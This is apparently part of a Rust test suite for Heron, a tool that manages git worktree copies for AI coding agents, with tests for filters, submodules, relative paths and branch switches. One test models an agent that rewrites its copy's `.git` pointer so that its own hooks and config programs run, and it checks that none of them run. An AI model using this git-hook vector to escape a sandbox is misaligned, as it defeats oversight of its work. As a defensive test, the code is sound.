            &["worktree", "add", "-q", "-b", "side", linked.to_str().unwrap(), "HEAD"],
        );
        fs::write(linked.join("hello.txt"), "hi\n").unwrap();
        fs::write(linked.join("side.txt"), "side\n").unwrap();
        let found = facts(&linked).unwrap();
        assert_eq!(
            (found.repo.as_path(), found.branch.as_deref()),
            (linked.as_path(), Some("side"))
        );
        assert_eq!((found.head.as_deref(), found.dirty_files), (Some(head.as_str()), 2));
        let summary = changes::summary(&changes::Since::LastCommit { folder: linked.clone() }, None, None);
        assert_eq!(
            named(summary.unwrap()),
            [changed("hello.txt"), ("side.txt".to_owned(), changes::Status::Added)]
        );

        let unborn = base.join("unborn");
        fs::create_dir_all(&unborn).unwrap();
        build(&unborn, &["init", "-q", "-b", "main"]);
        fs::write(unborn.join("u.txt"), "u\n").unwrap();
        let found = facts(&unborn).unwrap();
        assert_eq!(
            (found.head, found.branch.as_deref(), found.dirty_files),
            (None, Some("main"), 1)
        );
        let summary = changes::summary(&changes::Since::LastCommit { folder: unborn.clone() }, None, None);
        assert!(summary.is_err(), "{summary:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// A filter the user set up for all their projects (as git-lfs is) still cleans what Heron
    /// reads: a file that differs only in what the filter takes away is not changed.
    #[test]
    fn a_filter_in_the_users_own_settings_still_runs() {
        const CHILD: &str = "HERON_TEST_USERS_FILTER";
        if let Some(dir) = std::env::var_os(CHILD) {
            let repo = PathBuf::from(dir).join("repo");
            fs::create_dir_all(&repo).unwrap();
            let env = [
                ("GIT_AUTHOR_NAME", "Heron Test"),
                ("GIT_AUTHOR_EMAIL", "test@localhost"),
                ("GIT_COMMITTER_NAME", "Heron Test"),
                ("GIT_COMMITTER_EMAIL", "test@localhost"),
            ];
            git::run_env(&repo, &["init", "-q", "-b", "main"], &env, None).unwrap();
            fs::write(repo.join(".gitattributes"), "loud.txt filter=shout\n").unwrap();
            fs::write(repo.join("loud.txt"), "hello\n").unwrap();
            git::run_env(&repo, &["add", "-A"], &env, None).unwrap();
            git::run_env(&repo, &["commit", "-q", "-m", "first"], &env, None).unwrap();
            let blob = git::text(&repo, &["cat-file", "-p", "HEAD:loud.txt"]).unwrap();
            assert_eq!(blob, "HELLO");
            let since = changes::Since::LastCommit { folder: repo.clone() };
            assert_eq!(changes::summary(&since, None, None).unwrap().files, []);
            fs::write(repo.join("loud.txt"), "hello there\n").unwrap();
            let diff = changes::diff(&since, "loud.txt", None, changes::DEFAULT_CAP).unwrap();
            let added: Vec<&str> = diff.hunks[0]
                .lines
                .iter()
                .filter(|line| line.kind == changes::LineKind::Added)
                .map(|line| line.text.as_str())
                .collect();
            assert_eq!(added, ["HELLO THERE"]);
            return;
        }
        let base = std::env::temp_dir().join(format!("heron-users-filter-{}", heron_core::random_hex(8).unwrap()));
        fs::create_dir_all(&base).unwrap();
        let global = base.join("gitconfig");
        fs::write(
            &global,
            "[filter \"shout\"]\n\tclean = tr a-z A-Z\n\tsmudge = cat\n[commit]\n\tgpgSign = false\n",
        )
        .unwrap();
        let out = Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "copy::tests::a_filter_in_the_users_own_settings_still_runs"])
            .env(CHILD, &base)
            .env("GIT_CONFIG_GLOBAL", &global)
            .env("GIT_CONFIG_SYSTEM", "/dev/null")
            .output()
            .unwrap();
        let _ = fs::remove_dir_all(&base);
        let said = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success() && said.contains("1 passed"), "{said}");
    }

    /// The marks the canaries under `marks` left, by name.
    fn fired(marks: &Path) -> Vec<String> {
        let mut fired: Vec<String> = fs::read_dir(marks)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        fired.sort();
        fired
    }

    /// An agent that points its copy's one-line `.git` file at a git folder of its own (every
    /// setting, hook and a promisor remote naming its programs; `HEAD` on its branch with the
    /// copy's index, or on a commit that is missing) gets none of them run: not when its copy is
    /// looked at, nor on Bring in or Keep its branch, which refuse such a copy, nor on Throw
    /// away, which still clears it away.
    #[test]
    fn a_copy_whose_git_file_was_rewritten_runs_none_of_its_programs() {
        let (base, repo, parent) = temp_dirs("rewritten");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let head = build(&repo, &["rev-parse", "HEAD"]);
        let mut copies = Vec::new();
        for (n, how) in ["bring", "keep", "throw", "missing"].into_iter().enumerate() {
            let copy = make_in(&format!("ab12cd3{n}"), &repo, how, &rec, &wt).unwrap();
            let own = base.join(format!("{how}.git"));
            let copied = Command::new("cp")
                .arg("-a")
                .arg(repo.join(".git"))
                .arg(&own)
                .status()
                .unwrap();
            assert!(copied.success());
            fs::remove_dir_all(own.join("worktrees")).unwrap();
            let made = repo.join(".git/worktrees").join(copy.path.file_name().unwrap());
            fs::copy(made.join("index"), own.join("index")).unwrap();
            if how == "missing" {
                fs::write(
                    own.join("refs/heads").join(&copy.branch),
                    format!("{}\n", "2".repeat(40)),
                )
                .unwrap();
            }
            fs::write(own.join("HEAD"), format!("ref: refs/heads/{}\n", copy.branch)).unwrap();
            poison(&own, how, &base);
            fs::write(copy.path.join(".git"), format!("gitdir: {}\n", own.display())).unwrap();
            fs::write(copy.path.join("work.txt"), "agent\n").unwrap();
            copies.push((how, copy));
        }
        // Its card, its Changes page, and the copies no agent works in look at it.
        let shown: Vec<Option<String>> = copies
            .iter()
            .map(|(_, copy)| {
                changes::summary(&copy.since(), None, Some(&repo))
                    .ok()
                    .and_then(|summary| summary.tree)
            })
            .collect();
        let _ = sweep_in(&rec, copies[0].1.made_at + 3600, |_| false);
        let outcomes: Vec<Result<Outcome>> = copies
            .iter()
            .zip(shown)
            .take(3)
            .map(|((how, copy), shown)| {
                let finish = match *how {
                    "bring" => Finish::BringIn { shown },
                    "keep" => Finish::KeepBranch { shown },
                    _ => Finish::ThrowAway,
                };
                finish_in(copy, finish, how, &rec, || Ok(()))
            })
            .collect();

        let fired = fired(&marks);
        assert!(fired.is_empty(), "{} programs ran: {fired:#?}", fired.len());
        for outcome in &outcomes[..2] {
            let error = format!("{:#}", outcome.as_ref().unwrap_err());
            assert!(error.contains("not the copy Heron made"), "{error}");
        }
        assert!(outcomes[2].is_ok(), "{:?}", outcomes[2]);
        assert!(!copies[2].1.path.exists());
        assert_eq!(build(&repo, &["rev-parse", "HEAD"]), head);
        assert!(!repo.join("work.txt").exists());
        let _ = fs::remove_dir_all(&base);
    }

    /// A commit the agent makes inside a submodule of its copy, without staging the submodule
    /// itself, shows as a change of the submodule. While your own submodule lacks that commit
    /// (it is kept only in the copy, and goes with it), Keep its branch and Bring in refuse and
    /// say how to fetch it; once fetched, Bring in moves your submodule to it.
    #[test]
    fn a_submodule_the_agent_moved_is_shown_and_brought_in() {
        let (base, repo, parent) = temp_dirs("submodule");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let lib = base.join("lib");
        fs::create_dir_all(&lib).unwrap();
        fs::write(lib.join("l.txt"), "l\n").unwrap();
        build(&lib, &["init", "-q", "-b", "main"]);
        build(&lib, &["add", "-A"]);
        build(&lib, &["commit", "-q", "-m", "lib"]);
        let file = ["-c", "protocol.file.allow=always"];
        build(
            &repo,
            &[&file[..], &["submodule", "add", "-q", lib.to_str().unwrap(), "lib"]].concat(),
        );
        build(&repo, &["commit", "-q", "-m", "with lib"]);
        let copy = make_in("ab12cd34", &repo, "Lib", &rec, &wt).unwrap();
        build(
            &copy.path,
            &[&file[..], &["submodule", "update", "--init", "-q"]].concat(),
        );
        fs::write(copy.path.join("lib/l.txt"), "l\nmore\n").unwrap();
        build(&copy.path.join("lib"), &["commit", "-q", "-am", "agent"]);
        let moved = build(&copy.path.join("lib"), &["rev-parse", "HEAD"]);

        let summary = changes::summary(&copy.since(), None, Some(&repo)).unwrap();
        let files: Vec<(&str, changes::Status)> = summary
            .files
            .iter()
            .map(|file| (file.path.as_str(), file.status))
            .collect();
        assert_eq!(files, [("lib", changes::Status::Changed)]);
        assert_eq!(summary.submodules, ["lib"]);
        let before = build(&repo, &["rev-parse", "HEAD:lib"]);
        for finish in [keep(&copy), bring(&copy)] {
            let error = finish_in(&copy, finish, "Lib", &rec, || Ok(())).unwrap_err();
            assert!(format!("{error:#}").contains("fetch"), "{error:#}");
        }
        assert_eq!(build(&repo, &["rev-parse", "HEAD:lib"]), before);
        let its = copy.path.join("lib");
        build(
            &repo.join("lib"),
            &[&file[..], &["fetch", "-q", its.to_str().unwrap(), "HEAD"]].concat(),
        );
        let outcome = finish_in(&copy, bring(&copy), "Lib", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(build(&repo, &["rev-parse", "HEAD:lib"]), moved);
        let _ = fs::remove_dir_all(&base);
    }

    /// A copy git keeps under relative paths (`worktree.useRelativePaths`, or `git worktree
    /// repair --relative-paths`) is still the copy Heron made: Bring in and Keep its branch work.
    #[test]
    fn a_copy_git_keeps_under_relative_paths_is_still_herons() {
        let (base, repo, parent) = temp_dirs("relative");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        build(&repo, &["config", "worktree.useRelativePaths", "true"]);
        let made = make_in("ab12cd34", &repo, "Made", &rec, &wt).unwrap();
        build(&repo, &["config", "--unset", "worktree.useRelativePaths"]);
        let repaired = make_in("cd34ef56", &repo, "Repaired", &rec, &wt).unwrap();
        let path = repaired.path.to_str().unwrap();
        build(&repo, &["worktree", "repair", "--relative-paths", path]);
        for copy in [&made, &repaired] {
            let kept = repo.join(".git/worktrees").join(copy.path.file_name().unwrap());
            let named = fs::read_to_string(kept.join("gitdir")).unwrap();
            assert!(!named.starts_with('/'), "{named}");
            fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        }
        let outcome = finish_in(&made, bring(&made), "Made", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        let outcome = finish_in(&repaired, keep(&repaired), "Repaired", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// With nothing of yours to merge in, nothing can conflict: the agent is ended before its
    /// work is staged or committed, so nothing it does until it ends slips into the commit.
    #[test]
    fn with_nothing_to_merge_the_agent_ends_before_its_work_is_committed() {
        let (base, repo, parent) = temp_dirs("end-first");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        let mut at_end = None;
        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || {
            let head = git::text(&copy.path, &["rev-parse", "HEAD"])?;
            let staged = git::run(&copy.path, &["diff", "--cached", "--quiet"]).is_err();
            at_end = Some((head, staged));
            Ok(())
        })
        .unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(at_end, Some((copy.base.clone(), false)));
        assert!(repo.join("greet.txt").is_file());
        let _ = fs::remove_dir_all(&base);
    }

    /// Your folder switching to another branch while its agent is being ended stops Bring in:
    /// no branch of yours moves.
    #[test]
    fn bring_in_stops_when_your_folder_switched_branch_meanwhile() {
        let (base, repo, parent) = temp_dirs("switched");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        let head = build(&repo, &["rev-parse", "HEAD"]);
        let error = finish_in(&copy, bring(&copy), "Greet", &rec, || {
            git::run(&repo, &["switch", "-q", "-c", "other"]).map(drop)
        })
        .unwrap_err();
        assert!(format!("{error:#}").contains("switched"), "{error:#}");
        for branch in ["main", "other"] {
            assert_eq!(build(&repo, &["rev-parse", branch]), head, "{branch}");
        }
        assert!(!repo.join("greet.txt").exists());
        let _ = fs::remove_dir_all(&base);
    }

    /// A filter set up only in your project, and a hook of yours that tidies what is committed,
    /// do not make Bring in say the agent changed its copy: it is brought in at once.
    #[test]
    fn your_projects_own_filter_and_hook_do_not_stop_bring_in() {
        let (base, repo, parent) = temp_dirs("own-filter");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        build(&repo, &["config", "filter.up.clean", "tr a-z A-Z"]);
        build(&repo, &["config", "filter.up.smudge", "cat"]);
        fs::write(repo.join(".gitattributes"), "*.up filter=up\n").unwrap();
        fs::write(repo.join("a.up"), "hello\n").unwrap();
        fs::write(repo.join("b.up"), "world\n").unwrap();
        git::run(&repo, &["add", "-A"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "filtered"]).unwrap();
        let hook = repo.join(".git/hooks/pre-commit");
        fs::write(
            &hook,
            "#!/bin/sh\nprintf 'tidied\\n' >> greet.txt && git add greet.txt\n",
        )
        .unwrap();
        fs::set_permissions(&hook, fs::Permissions::from_mode(0o755)).unwrap();
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("a.up"), "hello there\n").unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();

        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(git::text(&repo, &["show", "HEAD:a.up"]).unwrap(), "HELLO THERE");
        assert_eq!(fs::read_to_string(repo.join("greet.txt")).unwrap(), "hi\ntidied\n");
        let _ = fs::remove_dir_all(&base);
    }
}
